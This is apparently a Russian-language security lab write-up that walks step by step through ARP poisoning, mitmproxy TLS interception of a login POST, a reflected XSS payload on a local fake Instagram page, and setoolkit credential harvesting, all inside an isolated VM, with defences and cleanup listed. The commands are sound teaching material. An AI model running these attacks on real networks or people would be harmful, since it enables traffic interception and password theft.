# 2. Сетевые наблюдения — воспроизведение руками

Схема (изолированная сеть в Linux-VM, все адреса лабораторные):

| Роль | IP | Где |
|---|---|---|
| Шлюз | `10.10.0.254` | bridge `lab2br` |
| Атакующий | `10.10.0.66` | netns `atk` |
| Жертва | `10.10.0.10` | netns `vic` |

## Подготовка (однократно)

```sh
# поднять стенд (bridge + два netns)
colima ssh -- sudo sh private/lab02-netns.sh

# DNS внутри netns жертвы (резолвер хоста из netns недоступен)
colima ssh -- sudo mkdir -p /etc/netns/vic
colima ssh -- sudo sh -c 'echo "nameserver 1.1.1.1" > /etc/netns/vic/resolv.conf'

# выпуск жертвы в интернет (нужен только для 2.2)
colima ssh -- sudo sh -c '
iptables -I FORWARD 1 -i lab2br -o eth0 -s 10.10.0.0/24 -j ACCEPT
iptables -I FORWARD 2 -i eth0 -o lab2br -d 10.10.0.0/24 -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT'
```

## Три терминала

```sh
# T1 — хост (шлюз)
colima ssh -- sudo -i

# T2 — атакующий
colima ssh -- sudo ip netns exec atk bash

# T3 — жертва
colima ssh -- sudo ip netns exec vic bash
```

Проверка: в T2 `ip -4 addr show v-atk` → `10.10.0.66`; в T3 `ip -4 addr show v-vic` → `10.10.0.10`.

---

## 2.1 Отравление ARP-кеша

**T2:**

```sh
sysctl -w net.ipv4.ip_forward=1
arpspoof -i v-atk -t 10.10.0.10 10.10.0.254 &
arpspoof -i v-atk -t 10.10.0.254 10.10.0.10 &
tcpdump -i v-atk -n icmp
```

**T3:** пакет жертвы создаёт ARP-запрос, атакующий отвечает подделкой:

```sh
ping -c 3 10.10.0.254
ip neigh show 10.10.0.254
```

Ожидаемо: `lladdr 92:15:dd:f7:8f:11` (это MAC `v-atk` из T2: `ip link show v-atk`). В T2 tcpdump видит `IP 10.10.0.10 > 10.10.0.254: ICMP echo request` — трафик жертвы проходит через атакующего.

Смысл: ARP не аутентифицирован; `ip_forward` превращает подмену в MITM. Защита: DAI, DHCP snooping, port security.

Стоп: `pkill arpspoof` в T2.

---

## 2.2 mitmproxy + arpspoof: подмена сертификата, пароль открытым текстом

Жертва ходит на **реальный сайт** `httpbin.org` (публичный тестовый полигон). Хост ничего не хостит — только роутер. Сертификат жертве подменяет сам mitmproxy на лету.

**T2 — отравление ARP:**

```sh
sysctl -w net.ipv4.ip_forward=1
sysctl -w net.ipv4.conf.all.send_redirects=0
arpspoof -i v-atk -t 10.10.0.10 10.10.0.254 &
arpspoof -i v-atk -t 10.10.0.254 10.10.0.10 &
```

**T3 — толчок и проверка кеша** (подождать ~5 секунд, пока arpspoof перезапишет запись):

```sh
ping -c 2 10.10.0.254
sleep 5
ip neigh show 10.10.0.254     # lladdr = MAC атакующего
```

**T2 — заворачиваем весь HTTPS в mitmproxy:**

```sh
iptables -t nat -A PREROUTING -i v-atk -p tcp --dport 443 -j REDIRECT --to-port 8080
mitmdump --mode transparent --listen-port 8080 --ssl-insecure \
  -s /Users/nikitamorozov/Dev/computer_security/private/lab02-mitm.py \
  -w /tmp/lab2.flows
```

**T3 — жертва смотрит сертификат и логинится на реальном сайте:**

```sh
# какой сертификат реально пришёл
openssl s_client -connect httpbin.org:443 -servername httpbin.org </dev/null 2>/dev/null \
  | openssl x509 -noout -issuer -subject

# GET страницы + POST формы (проверка цепочки НЕ отключена: --cacert вместо -k)
curl --cacert /root/.mitmproxy/mitmproxy-ca-cert.pem -sS -o /dev/null \
  -w 'GET  -> %{http_code}\n' https://httpbin.org/
curl --cacert /root/.mitmproxy/mitmproxy-ca-cert.pem -sS \
  -d 'username=bot&password=SuperSecret123' -o /dev/null \
  -w 'POST -> %{http_code}\n' https://httpbin.org/post
```

Ожидаемо:
- `issuer=CN = mitmproxy, O = mitmproxy`, `subject=CN = httpbin...` — сертификат подменён: mitmproxy сгенерировал его на лету и подписал своим CA;
- `GET -> 200`, `POST -> 200` — клиент принял подмену, потому что доверяет CA mitmproxy;
- на экране T2 mitmdump печатает:

```text
MITM_POST ... https://httpbin.org/post username=bot&password=SuperSecret123
```

Пароль виден открытым текстом. Проверка не ослаблена (`-k` не используется): это модель корпоративного TLS-inspection. Оригинальный ключ сайта не нужен — подменяется цепочка доверия.

Стоп (T2): `Ctrl-C`, затем:

```sh
iptables -t nat -D PREROUTING -i v-atk -p tcp --dport 443 -j REDIRECT --to-port 8080
pkill arpspoof
```

---

## 2.3 XSS на странице instagram.com (локальная копия)

XSS на реальном Instagram проводить нельзя, поэтому страница-копия с уязвимым параметром `bio` поднимается у нас (только для этого пункта).

**T1:**

```sh
mkdir -p /tmp/lab2site
openssl req -x509 -newkey rsa:2048 -nodes \
  -keyout /tmp/lab2site/key.pem -out /tmp/lab2site/cert.pem -days 1 \
  -subj "/CN=instagram.com" \
  -addext "subjectAltName=DNS:instagram.com,DNS:www.instagram.com,IP:10.10.0.254"
echo "10.10.0.254 instagram.com" >> /etc/hosts

python3 /Users/nikitamorozov/Dev/computer_security/private/lab02-site.py
```

**T1, вторым запуском (браузер):**

```sh
PLAYWRIGHT_BROWSERS_PATH=/home/nikitamorozov.guest/.cache/ms-playwright \
  /tmp/pw/bin/python /Users/nikitamorozov/Dev/computer_security/private/lab02-2.3.py
```

Ожидаемо:

```text
URL https://instagram.com/profile?bio=%3Cscript%3Ealert%281%29%3C/script%3E
DIALOGS ['1']
```

Chromium выполнил `<script>alert(1)</script>`: параметр `bio` отражается в HTML без экранирования. Защита: кодирование вывода, CSP, `HttpOnly`.

Уборка (T1): `pkill -f lab02-site.py`; `sed -i '\|10.10.0.254 instagram.com|d' /etc/hosts`.

---

## 2.4 setoolkit: фишинг с клонированием страницы

**T1 — страница-источник, которую SET будет клонировать:**

```sh
python3 /Users/nikitamorozov/Dev/computer_security/private/lab02-phish-clone.py
```

**T2 — SET:**

```sh
cd /opt/set
/tmp/set-venv/bin/python setoolkit
```

Меню (по порядку):

```text
1  Social-Engineering Attacks
2  Website Attack Vectors
3  Credential Harvester Attack Method
2  Site Cloner
IP address for the POST back: 10.10.0.66
Enter the url to clone:       http://10.10.0.254:8080/
```

Дождаться: `Credential Harvester is running on port 80`.

**T3 — жертва открывает клон и вводит логин/пароль:**

```sh
curl -sS -o /dev/null -w 'GET  -> %{http_code}\n' http://10.10.0.66/
curl -sS --http0.9 -o /dev/null -w 'POST -> %{http_code}\n' \
  -d 'username=victim&password=Hunter2!' http://10.10.0.66/
```

**T2:** `Ctrl-C` (выйти из SET), затем:

```sh
cat /opt/set/src/logs/harvester.log
```

Ожидаемо:

```text
username=victim
password=Hunter2!
```

SET клонировал страницу и переписал `action` формы на хост атакующего — жертва отправила пароль ему. Защита: WebAuthn/passkeys, менеджер паролей, обучение.

---

## Уборка после лабы

```sh
# T2
pkill arpspoof; pkill mitmdump; pkill -f setoolkit
iptables -t nat -D PREROUTING -i v-atk -p tcp --dport 443 -j REDIRECT --to-port 8080 2>/dev/null

# T1
pkill -f lab02-site.py; pkill -f lab02-phish-clone.py

# T3
ip neigh del 10.10.0.254 dev v-vic 2>/dev/null
```

Полная очистка стенда: `colima ssh -- sudo sh -c 'ip netns del atk; ip netns del vic; ip link del lab2br'`.
